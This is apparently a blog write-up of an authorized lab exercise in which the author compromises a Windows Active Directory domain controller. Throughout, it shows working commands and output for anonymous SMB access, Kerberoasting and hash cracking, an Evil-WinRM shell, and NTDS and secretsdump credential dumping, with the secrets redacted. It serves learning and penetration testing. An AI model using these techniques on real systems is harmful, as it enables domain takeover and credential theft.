---
title: "HackSmarter - MartiniAD (Easy)"
date: 2026-12-02 17:01:48 +0800
categories: [Security Labs, Hack Smarter]
tags: [Active Directory, Windows]
---

# MartiniAD (Easy)

## **Objective**

An adult beverage company "Martini Bars" recently had a corporate breach and the compliance and risk team dictates they perform a penetration test at one of their branch offices. The Hack Smarter team has been authorized to perform an internal black box pentest.

### **Initial Access**

The client has provided you with VPN access to their internal network, but no credentials.

As usual, add the IP to the `/etc/hosts`

```bash
10.0.19.123     martiniad.hsm
```

---

## Enumeration

Here is the full RustScan result.

```bash
└─$ rustscan -a martiniad.hsm -- -A -oN nmap.log

...

Scanning martiniad.hsm (10.0.19.123) [23 ports]
Discovered open port 445/tcp on 10.0.19.123
Discovered open port 3389/tcp on 10.0.19.123
Discovered open port 3268/tcp on 10.0.19.123
Discovered open port 135/tcp on 10.0.19.123
Discovered open port 53/tcp on 10.0.19.123
Discovered open port 139/tcp on 10.0.19.123
Discovered open port 49667/tcp on 10.0.19.123
Discovered open port 49664/tcp on 10.0.19.123
Discovered open port 88/tcp on 10.0.19.123
Discovered open port 636/tcp on 10.0.19.123
Discovered open port 464/tcp on 10.0.19.123
Discovered open port 49679/tcp on 10.0.19.123
Discovered open port 63050/tcp on 10.0.19.123
Discovered open port 49680/tcp on 10.0.19.123
Discovered open port 3269/tcp on 10.0.19.123
Discovered open port 49695/tcp on 10.0.19.123
Discovered open port 5985/tcp on 10.0.19.123
Discovered open port 9389/tcp on 10.0.19.123
Discovered open port 49666/tcp on 10.0.19.123
Discovered open port 49672/tcp on 10.0.19.123
Discovered open port 593/tcp on 10.0.19.123
Discovered open port 49713/tcp on 10.0.19.123
Discovered open port 389/tcp on 10.0.19.123

...

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-01 06:20:32Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126
| ssl-cert: Subject: commonName=DC01.DRY.MARTINI.BARS
| Issuer: commonName=DC01.DRY.MARTINI.BARS
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-11-30T06:12:57
| Not valid after:  2027-06-01T06:12:57
| MD5:     a43e bb5c 6fc6 f47d f373 b54d dbf6 f809
| SHA-1:   1d19 1826 22ea 1daa 4dfa b6cf 05cd 3518 b8fb a228
| SHA-256: c964 87ef 8ac9 4ff5 8a07 1e5f f2de d6b5 cf3f 5391 5188 9b41 bd17 fbe4 432a ad02
| -----BEGIN CERTIFICATE-----
| MIIC7jCCAdagAwIBAgIQFosZtmTen5VFLiPSMOgkpjANBgkqhkiG9w0BAQsFADAg
| MR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJBUlMwHhcNMjYxMTMwMDYxMjU3
| WhcNMjcwNjAxMDYxMjU3WjAgMR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJB
| UlMwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQDK96kAZx2W5ll5gvgt
| CalntBgu8HxVXKAg+fVcdH7W0ZCwjrDhNUkhNxq/FaMtxspPEgxKL601gHyCSkjI
| LhEZkONeLEEvck0x/lZTb5jhTG85Z+W0VthXUdLRFE9n9m5mpk/PJ565Bq7mXa4U
| xLP79V8ai7QbPTuoLC2i3v08rINvr1OQieHAbUbJ3Wj9flAa51NyJuk91SWk0HFL
| n6Rakqf+2WKbEveQEoTVfc8iJ2roMNonBHQ7Tz+XED/mtvfg2R4IeA9Z34f1VoiW
| JtdwJq0rAl9985bfMw7xK9qgnT/H5atHGUbkq5mkOtps01+sWDhJNhwyTkblZxnk
| 6EJ5AgMBAAGjJDAiMBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDAN
| BgkqhkiG9w0BAQsFAAOCAQEAN9iKyoFRlcPYk4pgVF64CPzcbcz5UPZ5F8eFDDJy
| ChNr+Pf3P+EOv338ciP2QZUU3qchbYKtmZPg0nFLAVpuHZ7LoiLp/tm7Tes37n/r
| BvKXVqkcTo37x3/x9s9AC43AI9uj/IfbfHXll/MMtI8Ybin6ZycBHM7PqOThPy2G
| WBeMnK834aBMmr7Eoq2wc7tguqyIDvUNRyHrwgGWdxfw/4r2O8OPjn3iKebQIbrs
| 1UqtBiCr/Pqj+rbR9e3+bU0sGsEuTEB8ssTLsQG76LqJpAeUNIZcrdqm1eRPb2Re
| xBa7FSebwZjqkQ+hT76QK0mciexVMNeFZK5HEGQuRJ+DQA==
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: DRY
|   NetBIOS_Domain_Name: DRY
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: DRY.MARTINI.BARS
|   DNS_Computer_Name: DC01.DRY.MARTINI.BARS
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-01T06:21:34+00:00
|_ssl-date: TLS randomness does not represent time
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49666/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49672/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49679/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49680/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49695/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49713/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
63050/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/1%Time=6B0E6736%P=x86_64-pc-linux-gnu%r(Te
SF:rminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02\
SF:0\0\0");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
```

The result shows the domain name and the name of the DC. 

```bash
|   DNS_Domain_Name: DRY.MARTINI.BARS
|   DNS_Computer_Name: DC01.DRY.MARTINI.BARS
```

I append them `/etc/hosts` as well.

```bash
10.0.19.123     martiniad.hsm DRY.MARTINI.BARS DC01.DRY.MARTINI.BARS
```

There is no web-related ports, so the first go-to port for me is SMB.

---

## Compromising `mprice` (SMB Anonymous Login)

Using `smbmap`, I have successfully authenticate myself anonymously.

```bash
└─$ smbmap -H martiniad.hsm -u 'guest' -p ''

...

[*] Detected 1 hosts serving SMB
[*] Established 1 SMB connections(s) and 1 authenticated session(s)

[+] IP: 10.0.19.123:445 Name: martiniad.hsm             Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        IPC$                                                    READ ONLY       Remote IPC
        NETLOGON                                                NO ACCESS       Logon server share
        notes                                                   READ, WRITE
        SYSVOL                                                  NO ACCESS       Logon server share
[*] Closed 1 connections
```

The notes share seems interesting, plus I have read and write access as well.

```bash
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        notes                                                   READ, WRITE
```

There is only one file called `notes.txt`. I found the credentials of `mprice`  in the file.

```bash
└─$ smbmap -H martiniad.hsm -u 'guest' -p '' -r notes -A notes.txt

...

[*] Detected 1 hosts serving SMB
[*] Established 1 SMB connections(s) and 1 authenticated session(s)
[*] Performing file name pattern match!
[+] Match found! Downloading: notes//notes.txt
[+] Starting download: notes\notes.txt (129 bytes)

...

└─$ cat 10.0.19.123-notes_notes.txt
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:xxxxxxxx
```

With this, I can prepare for BloodHound.

```bash
└─$ nxc smb DC01.DRY.MARTINI.BARS -u mprice -p xxxxxxxx --shares
SMB         10.0.19.123     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.0.19.123     445    DC01             [+] DRY.MARTINI.BARS\mprice:xxxxxxxxxx 
SMB         10.0.19.123     445    DC01             [*] Enumerated shares
SMB         10.0.19.123     445    DC01             Share           Permissions            Remark
SMB         10.0.19.123     445    DC01             -----           -----------            ------
SMB         10.0.19.123     445    DC01             ADMIN$                                 Remote Admin
SMB         10.0.19.123     445    DC01             C$                                     Default share
SMB         10.0.19.123     445    DC01             IPC$            READ                   Remote IPC
SMB         10.0.19.123     445    DC01             NETLOGON        READ                   Logon server share 
SMB         10.0.19.123     445    DC01             notes           READ,WRITE             
SMB         10.0.19.123     445    DC01             SYSVOL          READ                   Logon server share 
```

## BloodHound

I used `bloodyad` to collect the loots.

```bash
└─$ bloodyad -H DC01.DRY.MARTINI.BARS -d DRY.MARTINI.BARS -u mprice -p xxxxxxxxxx --dns 10.0.19.123 get bloodhound                                                                                                                           
[+] Connecting to LDAP server
[+] Connected to LDAP serrver
Dumping schema: 2it [00:00,  2.37it/s]
Generating lookuptable: 81it [00:02, 37.47it/s]
Dumping SDs: 100%|█████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 85/85 [00:18<00:00,  4.63it/s]
Dumping domains: 100%|███████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 1/1 [00:00<00:00,  1.59it/s]
Dumping users: 100%|█████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 6/6 [00:00<00:00, 27.09it/s]
Dumping computers: 100%|█████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 1/1 [00:00<00:00,  4.71it/s]
Dumping groups: 100%|█████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 51/51 [00:00<00:00, 199.99it/s]
Dumping GPOs: 100%|██████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 2/2 [00:00<00:00,  9.24it/s]
Dumping OUs: 100%|███████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 1/1 [00:00<00:00,  4.77it/s]
Dumping Containers: 100%|██████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████| 19/19 [00:00<00:00, 77.46it/s]
[+] Bloodhound data saved to 20261201T072223_Bloodhound.zip
[+] Found 0 trusts
```

The `mprice` account has no outbound control nor in any useful groups. 

![image.png](/assets/images/MartiniAD/image.png)

The `athena.t0`  account might be important later.

However, when I search for Kerberoastable user, I found the `athena_svc` account.

![image.png](/assets/images/MartiniAD/image%201.png)

 I can use Evil-WinRM to interact with it.

![image.png](/assets/images/MartiniAD/image%202.png)

---

## Compromising `athena_svc` (Kerberoasting)

Knowing that `athena_svc` is Kerberoastable, I include it in `kerberoasting.txt` and begin the attack.

```bash
└─$ nxc ldap DC01.DRY.MARTINI.BARS -u mprice -p xxxxxxxxxx --kerberoasting kerberoasting.txt
LDAP        10.0.19.123     389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)
LDAP        10.0.19.123     389    DC01             [+] DRY.MARTINI.BARS\mprice:xxxxxxxxxx
LDAP        10.0.19.123     389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.0.19.123     389    DC01             [*] Total of records returned 1
LDAP        10.0.19.123     389    DC01             [*] sAMAccountName: ATHENA_SVC, memberOf: ['CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS', 'CN=Remote Desktop Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS'], pwdLastSet: 2026-01-21 02:20:32.856622, lastLogon: <never>
LDAP        10.0.19.123     389    DC01             $krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS\ATHENA_SVC*$xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx...
```

Finally, use HashCat to find the password.

```bash
└─$ john athena_svc.hash --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
xxxxxxxxxxx    (?)     
1g 0:00:00:40 DONE (2026-12-01 15:41) 0.02452g/s 319381p/s 319381c/s 319381C/s 1elexus..1desmemoriado
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

And now, the `athena_svc` account is compromised.

```bash
└─$ evil-winrm -i DC01.DRY.MARTINI.BARS -u athena_svc -p xxxxxxxxxx
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\ATHENA_SVC\Documents> dir
*Evil-WinRM* PS C:\Users\ATHENA_SVC\Documents> cd ..
*Evil-WinRM* PS C:\Users\ATHENA_SVC> dir

    Directory: C:\Users\ATHENA_SVC

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-r---          4/1/2025   2:24 PM                Contacts
d-r---          4/1/2025   2:24 PM                Desktop
d-r---         12/1/2026   2:50 AM                Documents
d-r---          4/1/2025   2:24 PM                Downloads
d-r---          4/1/2025   2:24 PM                Favorites
d-r---          4/1/2025   2:24 PM                Links
d-r---          4/1/2025   2:24 PM                Music
d-r---          4/1/2025   2:24 PM                Pictures
d-r---          4/1/2025   2:24 PM                Saved Games
d-r---          4/1/2025   2:24 PM                Searches
d-r---          4/1/2025   2:24 PM                Videos
```

---

## Compromising Administrator (PowerShell History)

> The intended attack path should be compromising `athena.t0` first, which for some reason I forgot. I will cover that later.
{: .prompt-tip }

After landing with Evil-WinRM, I did some manual digging, trying to find if there is any forgotten credentials waiting for me to discover. Unfortunately, I can’t find any of them.

So I decided to use WinPEAS. After scanning through the large output, I found there is a PS History file.

```bash
PowerShell Settings (T1059.001)
    PowerShell v2 Version: 2.0
    PowerShell v5 Version: 5.1.26100.1882
    PowerShell Core Version:
    Transcription Settings:
    Module Logging Settings:
    Scriptblock Logging Settings:
    PS history file: C:\Users\ATHENA_SVC\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
    PS history size: 46B
```

The files contains a `net user` command with the administrator password…

```bash
*Evil-WinRM* PS C:\Users> type C:\Users\ATHENA_SVC\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
net user administrator xxxxxxxxxxxxx
```

With the administrator credentials, I can dump the NTDS and find the NT hash of the `krbtgt` account.

```bash
└─$ nxc smb DC01.DRY.MARTINI.BARS -u administrator -p xxxxxxxxxxxxxxxxx --ntds
SMB         10.0.19.123     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.0.19.123     445    DC01             [+] DRY.MARTINI.BARS\administrator:xxxxxxxxxxxxxxxxxxxx (Pwn3d!)
SMB         10.0.19.123     445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...

...

SMB         10.0.19.123     445    DC01             krbtgt:502:xxxxxxxxxxxxxxxxxxxx:xxxxxxxxxxxx:::
```

---

## Compromising `athena.t0` (Password Reuse)

After reading [zephyr’s writeup]([https://www.zephyrph.site/#/writeups/martiniad](https://www.zephyrph.site/#/writeups/martiniad)), I realized I overlooked the `athena.t0` account.

The `athena.t0` is sharing the same password with `athena_svc`!

```bash
└─$ nxc smb DC01.DRY.MARTINI.BARS -u athena.t0 -p xxxxxxxxxxxxxx --shares                                                                                                                                                                    
SMB         10.0.19.123     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.0.19.123     445    DC01             [+] DRY.MARTINI.BARS\athena.t0:xxxxxxxxx (Pwn3d!)
SMB         10.0.19.123     445    DC01             [*] Enumerated shares
SMB         10.0.19.123     445    DC01             Share           Permissions            Remark
SMB         10.0.19.123     445    DC01             -----           -----------            ------
SMB         10.0.19.123     445    DC01             ADMIN$          READ,WRITE             Remote Admin
SMB         10.0.19.123     445    DC01             C$              READ,WRITE             Default share
SMB         10.0.19.123     445    DC01             IPC$            READ                   Remote IPC
SMB         10.0.19.123     445    DC01             NETLOGON        READ,WRITE             Logon server share 
SMB         10.0.19.123     445    DC01             notes           READ,WRITE             
SMB         10.0.19.123     445    DC01             SYSVOL          READ,WRITE             Logon server share 
```

Because `athena.t0` is a tier 0 account, it is relatively easier to obtaining the NT hash of the `krbtgt` account in this way.

![image.png](/assets/images/MartiniAD/image%203.png)

I tried `secretdump` after reading [0xb0b’s writeup](https://0xb0b.gitbook.io/writeups/hack-smarter-labs/2026/martiniad) for the very first time, and it works :).

```bash
└─$ secretsdump.py athena.t0:xxxxxxxxx@DC01.DRY.MARTINI.BARS
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

...

krbtgt:502:xxxxxxxxxxxxxxxxxxxxxxxxx:xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx:::
```
